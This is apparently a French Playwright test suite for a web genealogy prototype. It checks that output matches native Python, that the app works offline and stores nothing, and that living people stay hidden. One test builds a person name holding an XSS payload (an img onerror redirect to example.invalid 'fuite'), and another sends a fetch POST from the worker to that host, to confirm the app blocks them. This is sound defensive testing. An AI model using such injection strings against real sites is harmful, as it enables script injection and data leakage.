#!/usr/bin/env python3
"""Recette du prototype Web dans Chromium, données fictives seulement.

    python3 tests/navigateur_web.py [--pyodide pyodide-X.tgz] [--mesures]

Vérifie : parité octet pour octet avec le Python natif, aucune transmission, fonctionnement hors ligne,
aucun stockage, erreurs sans trace. --mesures ajoute volumes transférés et temps sur trois tailles d'arbre.
"""
import argparse, json, pathlib, statistics, sys, tempfile, threading, time

RACINE = pathlib.Path(__file__).resolve().parents[1]
sys.path.insert(0, str(RACINE))
sys.path.insert(0, str(RACINE / "outils"))
import disque  # noqa: E402
import web     # noqa: E402
from playwright.sync_api import sync_playwright  # noqa: E402

TEMOIN = "Zzfictif-Temoin-7Q"
FICHIER = "fichier-temoin-9K.ged"


def arbre(n, nom_centre=TEMOIN):
    """Ascendance fictive : la personne k a pour parents 2k et 2k+1. Une partie est vivante."""
    lignes, familles = ["0 HEAD", "1 CHAR UTF-8"], []
    for k in range(1, n + 1):
        g = k.bit_length()
        nom = nom_centre if k == 1 else f"Fictif{k} /Essai/"
        lignes += [f"0 @I{k}@ INDI", f"1 NAME {nom}", "1 SEX " + ("F" if k % 2 and k > 1 else "M"),
                   "1 BIRT", f"2 DATE {max(1500, 2010 - 28 * g)}", "2 PLAC Lyon, Rhône, France"]
        if g > 3:
            lignes += ["1 DEAT", f"2 DATE {max(1560, 2070 - 28 * g)}"]
        if 2 * k <= n:
            lignes.append(f"1 FAMC @F{k}@")
            familles += [f"0 @F{k}@ FAM", f"1 HUSB @I{2 * k}@"] + ([f"1 WIFE @I{2 * k + 1}@"] if 2 * k < n else [])
    return "\n".join(lignes + familles + ["0 TRLR"]) + "\n"


def natif(ged, centre_nom, langue, montrer, dossier):
    f = dossier / "natif.ged"
    f.write_bytes(ged)
    personnes = disque.lire_gedcom(f)
    centre = next(i for i, p in personnes.items() if p["nom"] == centre_nom)
    disque.LANGUE = langue
    return disque.construire(personnes, [centre], montrer, "", langue, ["fr"], disque.charger_historique(), carnet_page=False)[0]


class Page:
    def __init__(self, navigateur, url, langue="fr-FR"):
        self.contexte = navigateur.new_context(locale=langue, accept_downloads=True)
        self.url, self.messages, self.requetes = url, [], []
        self.contexte.on("request", lambda r: self.requetes.append((r.method, r.url, r.post_data)))
        self.pg = self.contexte.new_page()
        self.pg.on("console", lambda m: self.messages.append(m.text))
        self.pg.on("pageerror", lambda e: self.messages.append(str(e)))

    def charger(self):
        debut = time.perf_counter()
        self.pg.goto(self.url) if self.pg.url == "about:blank" else self.pg.reload()
        self.pg.wait_for_selector("#demo:enabled", timeout=60000)
        return time.perf_counter() - debut

    def ouvrir(self, ged, nom=FICHIER):
        debut = time.perf_counter()
        self.pg.set_input_files("#fichier", files=[{"name": nom, "mimeType": "text/plain", "buffer": ged}])
        self.pg.wait_for_selector("#fichier:enabled", timeout=300000)
        return time.perf_counter() - debut

    def centrer(self, nom):
        self.pg.fill("#recherche", nom)
        self.pg.locator("#resultats button").first.wait_for(timeout=120000)
        debut = time.perf_counter()
        self.pg.locator("#resultats button").first.click()
        self.pg.wait_for_selector("#enregistrer:visible", timeout=300000)
        self.disque()
        return time.perf_counter() - debut

    def disque(self):
        """Attend que le disque soit dessiné (deux images après l'arrivée de la toile)."""
        for _ in range(6000):
            for f in self.pg.frames:
                if f.url == "about:srcdoc":
                    try:
                        if f.evaluate("""() => document.querySelector('canvas')?.width > 0 && document.readyState === 'complete'
                                && new Promise(ok => requestAnimationFrame(() => requestAnimationFrame(() => ok(true))))"""):
                            return f
                    except Exception:  # cadre remplacé pendant l'attente
                        pass
            self.pg.wait_for_timeout(50)
        raise AssertionError("disque non dessiné")

    def enregistre(self):
        with self.pg.expect_download() as d:
            self.pg.click("#enregistrer")
        assert d.value.suggested_filename == "disque.html"
        return pathlib.Path(d.value.path()).read_text(encoding="utf-8")


def verifier(navigateur, url, serveur, dossier):
    demo = (RACINE / "exemple-fictif.ged").read_bytes()
    essais = [("démo", demo, "François Exemple"), ("2000", arbre(2000).encode(), TEMOIN)]
    p = Page(navigateur, url)
    p.charger()
    apres_chargement = len(serveur.journal)
    p.contexte.set_offline(True)  # tout le reste se fait réseau coupé

    for titre, ged, centre in essais:
        p.ouvrir(ged)
        p.centrer(centre)
        for langue in ("fr", "en"):
            for montrer in (True, False):
                p.pg.set_checked("#masquer", not montrer)
                p.pg.wait_for_selector("#demo:enabled", timeout=60000)
                p.pg.select_option("#langue", langue)
                p.pg.wait_for_selector("#demo:enabled", timeout=60000)
                assert p.enregistre() == natif(ged, centre, langue, montrer, dossier), (titre, langue, montrer)
                print(f"parité octet pour octet : arbre {titre}, {langue}, vivants {'affichés' if montrer else 'masqués'}")
        p.pg.set_checked("#masquer", False)
        p.pg.wait_for_selector("#demo:enabled")
    p.pg.click("#demo")
    p.pg.wait_for_selector("#enregistrer:visible")
    disc = p.disque()
    assert disc.evaluate("() => { try { localStorage.length; return false } catch { return true } }")
    print("disque utilisable hors ligne ; son cadre n'a accès à aucun stockage")

    for contenu in (b"", b"\x00\xff\x13" * 1000, TEMOIN.encode(), b"0 @I1@ INDI\n1 FAMC @F9@\n0 TRLR\n"):
        p.ouvrir(contenu)
        assert p.pg.inner_text("#etat"), contenu[:20]
    assert p.messages == [], p.messages
    print("fichiers vides, binaires ou incomplets : message générique ou lecture, rien en console")

    # Nom piégé : il ne doit ni s'exécuter ni provoquer de requête.
    piege = '<img src=x onerror="location=\'https://example.invalid/fuite\'"></script>'
    p.contexte.set_offline(False)
    p.ouvrir(arbre(31, piege).encode())
    p.centrer("onerror")
    p.disque().click("canvas#c", position={"x": 200, "y": 200})
    p.pg.wait_for_timeout(1000)

    stockage = p.pg.evaluate("""async () => [localStorage.length, sessionStorage.length, document.cookie,
        (await indexedDB.databases()).length, (await caches.keys()).length]""")
    assert stockage == [0, 0, "", 0, 0], stockage
    print("aucun stockage : localStorage, sessionStorage, cookies, IndexedDB et Cache vides")

    # La règle de sécurité vaut aussi dans le moteur : même du JavaScript ne peut pas envoyer ailleurs.
    p.contexte.route("https://example.invalid/**", lambda r: r.fulfill(body="ok", headers={"Access-Control-Allow-Origin": "*"}))
    ouvrier = p.pg.workers[0]
    assert ouvrier.evaluate("() => fetch('https://example.invalid/x', {method: 'POST', body: 'x'}).then(() => 'parti', () => 'bloqué')") == "bloqué"
    print("requête externe tentée depuis le moteur : bloquée")

    externes = [r for r in p.requetes if not r[1].startswith((url, "blob:", "data:", "about:")) and r[1] != "https://example.invalid/x"]
    assert not externes, externes
    assert not [r for r in p.requetes if r[0] != "GET" and r[1].startswith(url)]
    tout = json.dumps(serveur.journal) + json.dumps(p.requetes)
    for interdit in (TEMOIN, "Fictif1", FICHIER, "Exemple/"):
        assert interdit not in tout, interdit
    assert all("?" not in chemin for _, chemin, *_ in serveur.journal)
    print(f"requêtes : {len(serveur.journal)} GET de fichiers du même site (dont {apres_chargement} au chargement), aucune donnée")
    p.contexte.close()


# Retient les demandes de disque pour observer la page pendant le calcul ; « casser » les fait échouer.
RETENUE = """
const envoyer = Worker.prototype.postMessage;
window.retenus = [];
Worker.prototype.postMessage = function (m, ...reste) {
  if (window.retenir && m.action === "disque") return window.retenus.push(() => envoyer.call(this, m, ...reste));
  if (window.casser && m.action === "disque") m = { ...m, centre: "@absent@" };
  return envoyer.call(this, m, ...reste);
};
window.relacher = () => { window.retenir = false; window.retenus.splice(0).forEach(f => f()); };
"""


def masquage_pendant_calcul(navigateur, url, dossier):
    """Aucune sortie antérieure ne doit rester disponible dès qu'un autre disque est demandé."""
    ged = arbre(4095).encode()
    p = Page(navigateur, url)
    p.contexte.add_init_script(RETENUE)
    p.charger()
    p.ouvrir(ged)
    p.centrer(TEMOIN)
    assert TEMOIN in p.enregistre()
    telecharges = []
    p.pg.on("download", lambda d: telecharges.append(d))

    def indisponible(etape):
        assert p.pg.locator("#enregistrer").is_hidden(), etape
        p.pg.evaluate("document.getElementById('enregistrer').click()")  # même forcé, rien ne sort
        p.pg.wait_for_timeout(200)
        assert not telecharges, etape
        assert p.pg.locator("#vue").is_hidden(), etape
        assert p.pg.locator("#resultats button").count() == 0, etape

    for action, etape in ((lambda: p.pg.set_checked("#masquer", True), "masquage"),
                          (lambda: p.pg.select_option("#langue", "en"), "langue")):
        p.pg.evaluate("window.retenir = true")
        action()
        indisponible(etape)
        p.pg.evaluate("window.relacher()")
        p.pg.wait_for_selector("#enregistrer:visible")
        assert p.enregistre() == natif(ged, TEMOIN, p.pg.input_value("#langue"), False, dossier), etape
        telecharges.clear()
    fichier = p.enregistre()
    assert TEMOIN not in fichier and "Fictif2 Essai" not in fichier
    telecharges.clear()
    print("calcul retardé : aucun enregistrement possible avant le résultat demandé, fichier enregistré masqué")

    # Suggestions de centre en mode masqué : ni nom ni année d'une personne vivante.
    for question in (TEMOIN, "Fictif2 ", "Fictif"):
        p.pg.fill("#recherche", question)
        p.pg.wait_for_timeout(500)
        propositions = p.pg.locator("#resultats").inner_text()
        assert TEMOIN not in propositions and "Fictif2 " not in propositions + " ", (question, propositions)
        for vivant in range(2, 8):
            assert f"Fictif{vivant} Essai" not in propositions, (question, propositions)
    assert p.pg.locator("#resultats button").count(), "les personnes décédées restent proposées"
    p.pg.set_checked("#masquer", False)
    p.pg.wait_for_selector("#enregistrer:visible")
    p.pg.fill("#recherche", TEMOIN)
    p.pg.locator("#resultats button").first.wait_for()
    p.pg.set_checked("#masquer", True)
    assert p.pg.input_value("#recherche") == "" and p.pg.locator("#resultats button").count() == 0
    p.pg.wait_for_selector("#enregistrer:visible")
    print("mode masqué : aucune personne vivante dans les suggestions")

    p.pg.evaluate("window.casser = true")
    p.pg.set_checked("#masquer", False)
    p.pg.wait_for_selector("#demo:enabled")
    telecharges.clear()
    indisponible("erreur")
    print("erreur de calcul : enregistrement indisponible")

    p.pg.evaluate("window.casser = false")
    p.pg.set_checked("#masquer", True)
    p.pg.wait_for_selector("#enregistrer:visible")
    p.pg.click("#demo")
    p.pg.wait_for_selector("#enregistrer:visible")
    assert "François Exemple" not in p.enregistre()
    print("démonstration avec masquage : disque affiché, centre vivant masqué")
    p.contexte.close()


# Retient la lecture du fichier choisi, puis la fait aboutir ou échouer à la demande.
LECTURE = """
const lire = Blob.prototype.arrayBuffer;
window.retenue = null;
File.prototype.arrayBuffer = function () {
  if (!window.retenir) return lire.call(this);
  return new Promise((ok, non) => { window.retenue = { ok: () => lire.call(this).then(ok), non: () => non(new DOMException("refus", "NotReadableError")) }; });
};
"""


def changement_de_fichier(navigateur, url):
    """Choisir un autre fichier retire l'ancien arbre avant même que le nouveau soit lu."""
    p = Page(navigateur, url)
    p.contexte.add_init_script(LECTURE)
    p.charger()
    p.ouvrir(arbre(4095).encode())
    telecharges = []
    p.pg.on("download", lambda d: telecharges.append(d))
    choisir = lambda contenu: p.pg.set_input_files("#fichier", files=[{"name": FICHIER, "mimeType": "text/plain", "buffer": contenu}])

    def retire(etape):
        assert p.pg.locator("#enregistrer").is_hidden(), etape
        p.pg.evaluate("document.getElementById('enregistrer').click()")
        p.pg.wait_for_timeout(200)
        assert not telecharges, etape
        assert p.pg.locator("#vue").is_hidden() and p.pg.locator("#centre").is_hidden(), etape
        assert p.pg.input_value("#recherche") == "" and p.pg.locator("#resultats button").count() == 0, etape

    for issue in ("non", "ok"):  # lecture refusée, puis lecture lente d'un fichier vide
        p.centrer(TEMOIN)
        p.pg.fill("#recherche", TEMOIN)
        p.pg.locator("#resultats button").first.wait_for()
        p.pg.evaluate("window.retenir = true")
        choisir(b"")
        retire("lecture en cours")
        p.pg.evaluate(f"window.retenir = false; window.retenue.{issue}()")
        p.pg.wait_for_selector("#fichier:enabled", timeout=10000)
        retire("après lecture " + issue)
        assert p.pg.inner_text("#etat") in ("Lecture du fichier impossible. Choisissez-le à nouveau.",
                                            "Aucune personne trouvée dans ce fichier."), p.pg.inner_text("#etat")
        p.ouvrir(arbre(4095).encode())  # nouvel essai possible, avec le même nom de fichier
    assert p.messages == [], p.messages
    print("changement de fichier : ancien arbre retiré dès la sélection, lecture refusée ou lente comprise")
    p.contexte.close()


def mesurer(navigateur, url, serveur):
    froid, chaud, volumes = [], [], None
    for _ in range(5):
        p = Page(navigateur, url)
        del serveur.journal[:]
        froid.append(p.charger())
        volumes = volumes or (sum(j[3] for j in serveur.journal), sum(j[4] for j in serveur.journal), len(serveur.journal))
        del serveur.journal[:]
        chaud.append(p.charger())
        apres = (sum(j[3] for j in serveur.journal), len(serveur.journal))
        p.contexte.close()
    print(f"\nchargement initial : {volumes[0] / 1e6:.2f} Mo transférés (gzip), {volumes[1] / 1e6:.2f} Mo décompressés, {volumes[2]} requêtes")
    print(f"rechargement : {apres[0]} octets, {apres[1]} requêtes")
    print(f"prêt à froid : {statistics.median(froid):.1f} s · à chaud : {statistics.median(chaud):.1f} s (médianes de 5, serveur local)")
    for n in (207, 2000, 10000, 50000):
        ged = arbre(n).encode()
        lecture, disc = [], []
        for _ in range(3):
            p = Page(navigateur, url)
            p.charger()
            lecture.append(p.ouvrir(ged))
            disc.append(p.centrer(TEMOIN))
            taille = len(p.enregistre().encode())
            p.contexte.close()
        with tempfile.TemporaryDirectory() as d:
            debut = time.perf_counter()
            natif(ged, TEMOIN, "fr", True, pathlib.Path(d))
            python = time.perf_counter() - debut
        print(f"{n:>6} personnes ({len(ged) / 1e6:.1f} Mo) : lecture {statistics.median(lecture):.2f} s, disque affiché "
              f"{statistics.median(disc):.2f} s, page {taille / 1e6:.2f} Mo ; Python natif sans affichage {python:.2f} s")


if __name__ == "__main__":
    a = argparse.ArgumentParser()
    a.add_argument("--pyodide")
    a.add_argument("--mesures", action="store_true")
    o = a.parse_args()
    with tempfile.TemporaryDirectory() as d:
        dossier = pathlib.Path(d)
        web.assembler(dossier / "site", o.pyodide)
        serveur = web.serveur(dossier / "site")
        serveur.journal = []
        threading.Thread(target=serveur.serve_forever, daemon=True).start()
        url = f"http://127.0.0.1:{serveur.server_port}/"
        with sync_playwright() as pw:
            navigateur = pw.chromium.launch()
            print("Chromium", navigateur.version)
            verifier(navigateur, url, serveur, dossier)
            masquage_pendant_calcul(navigateur, url, dossier)
            changement_de_fichier(navigateur, url)
            if o.mesures:
                mesurer(navigateur, url, serveur)
        serveur.shutdown()
    print("OK")
